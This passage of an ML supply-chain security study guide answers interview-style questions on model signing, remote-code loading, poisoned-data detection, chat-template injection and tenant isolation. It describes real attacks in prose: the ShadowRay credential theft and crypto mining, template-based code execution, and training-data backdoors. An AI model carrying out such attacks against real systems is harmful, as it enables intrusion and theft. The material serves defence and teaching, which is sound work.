<details><summary>10. How does OpenSSF model signing with Sigstore work, and why "keyless"?</summary>

The signer authenticates with an OIDC identity (a person or a CI workflow), gets a short-lived
certificate from Fulcio binding an ephemeral key to that identity, signs a manifest of all model
files, and the signature is logged in Rekor. Verifiers check the signature, the certificate
chain, the transparency log inclusion, and that the identity matches policy. "Keyless" means no
long-lived private key to steal or rotate; the trust anchor becomes the identity provider and the
log. Risks shift to the CI identity: a compromised workflow can sign.
</details>

<details><summary>11. A data scientist wants `trust_remote_code=True` for a new model. How do you respond?</summary>

Explain it executes Python from the model repo at load time. Options: use a version of the model
supported natively by `transformers` (many become native after release); otherwise pin the
exact commit, review the modeling code, vendor it into our repo (so changes go through code
review), and load with `trust_remote_code` only from the vendored, pinned copy in a sandboxed
environment. Never load it from `main`.
</details>

<details><summary>12. What's the ShadowRay lesson for platform teams?</summary>

Ray's job submission API had no authentication by default because it was designed for trusted
networks, and many clusters ended up internet-exposed. Attackers submitted jobs that stole
credentials (cloud keys, model hub tokens, database passwords from env) and mined crypto on
GPUs. The lesson: ML infrastructure needs the same baseline as any production service (auth,
private networking, least-privilege credentials, monitoring), and "the vendor says it's by
design" doesn't transfer the risk.
</details>

<details><summary>13. How would you detect poisoned samples in a labelled dataset before training?</summary>

Provenance first (who contributed each sample; drop or quarantine untrusted sources). Then
label-quality analysis: train a reference model on trusted data and flag samples whose label
gets low probability (confident learning); look for features or tokens over-represented in
flagged samples (trigger candidates); cluster representations per class and look for small,
separable sub-clusters (activation clustering, spectral signatures); deduplicate near-duplicates
(poison is often templated). Send flagged samples to human review, and track contributor-level
statistics.
</details>

<details><summary>14. Why are chat templates a supply-chain risk?</summary>

Tokenizer configs on model hubs include Jinja2 chat templates that inference code renders on
every request. If rendered in a non-sandboxed Jinja environment, a malicious template is
server-side template injection, i.e. RCE (CVE-2024-34359 in llama-cpp-python). Even sandboxed,
a template can subtly change how prompts are formatted (e.g. inject hidden system text). Review
templates on intake, render with a sandboxed environment, and pin them.
</details>

<details><summary>15. What belongs in an ML-BOM, and when does it pay off?</summary>

Model identity and version/digest, base model(s) with digests, training and fine-tuning datasets
(with snapshot hashes and licenses), training code commit, framework and dependency versions,
hyperparameters, evaluation results, intended use and limitations (model card), and signatures
or attestations. It pays off during incidents ("a dataset we used was poisoned or must be removed
for legal reasons: which models are affected?") and for regulation (EU AI Act documentation
duties for general-purpose AI models).
</details>

<details><summary>16. You must run untrusted models submitted by customers in a multi-tenant inference service. What's your isolation design?</summary>

Accept only code-free formats, validated by a hardened parser in a sandbox. Each tenant's models
run in separate microVMs or gVisor sandboxes with dedicated GPUs, or MIG slices where the
threat model allows (be aware of shared-memory leaks such as LeftoverLocals and container-toolkit
escapes). No network egress from model workers, no credentials in their environment, minimal
images, patched drivers and toolkits, and resource quotas. Don't allow custom code or custom ops;
if you must, treat them as arbitrary code in the strongest isolation tier.
</details>

## Further reading
- Python docs: `pickle` (the warning at the top), `pickletools`; Trail of Bits, *Never a dill
  moment: Exploiting machine learning pickle files* (2021) and the Fickling tool.
- Hugging Face docs: *Pickle scanning*, *safetensors*; Trail of Bits safetensors security audit (2023).
- PyTorch docs: `torch.load(weights_only=...)` and the security advisory for CVE-2025-32434.
- Keras docs on `safe_mode`; Protect AI `modelscan`; `picklescan`.
- JFrog (2024) and ReversingLabs (2025, nullifAI) reports on malicious models on Hugging Face;
  Unit 42 on model namespace reuse (2025).
- Gu, Dolan-Gavitt, Garg, *BadNets* (2017); Shafahi et al., *Poison Frogs!* (2018); Turner et al.,
  *Label-Consistent Backdoor Attacks* (2019); Tran et al., *Spectral Signatures in Backdoor Attacks*
  (2018); Chen et al., *Detecting Backdoor Attacks on Deep Neural Networks by Activation
  Clustering* (2018); Wang et al., *Neural Cleanse* (2019).
- Carlini et al., *Poisoning Web-Scale Training Datasets is Practical* (IEEE S&P 2024).
- Souly et al. / Anthropic, UK AISI & Alan Turing Institute, *Poisoning attacks on LLMs require a
  near-constant number of poison samples* (2025).
- Hubinger et al., *Sleeper Agents* (2024); Rando & Tramèr, *Universal Jailbreak Backdoors from
  Poisoned Human Feedback* (2023).
- Northcutt, Jiang, Chuang, *Confident Learning: Estimating Uncertainty in Dataset Labels* (JAIR 2021).
- OpenSSF *Model Signing* specification and `model_signing` library; Sigstore docs; SLSA v1.0;
  in-toto; TUF; CycloneDX ML-BOM; SPDX 3.0 AI/Dataset profiles.
- Oligo on ShadowRay; Wiz on Probllama, CVE-2024-0132 and NVIDIAScape; Trail of Bits on
  LeftoverLocals.
- OWASP LLM Top 10 2025: LLM03 Supply Chain, LLM04 Data and Model Poisoning.
  MITRE ATLAS: AML.T0010 (ML Supply Chain Compromise), AML.T0020 (Poison Training Data),
  AML.T0018 (Backdoor ML Model). NIST AI 100-2 (adversarial ML taxonomy).

## Ethics & legal note
Never upload malicious models, poisoned datasets or proof-of-concept packages to public hubs or
registries, even with warnings in the README: automated pipelines and users will pull them.
Keep payloads benign (write a marker file), run them only in your sandbox, and report findings
in hubs, loaders or ML infrastructure through the maintainers' security process. Poisoning
public datasets you don't own (Wikipedia, web crawls) to "demonstrate" an attack harms everyone
who trains on them.
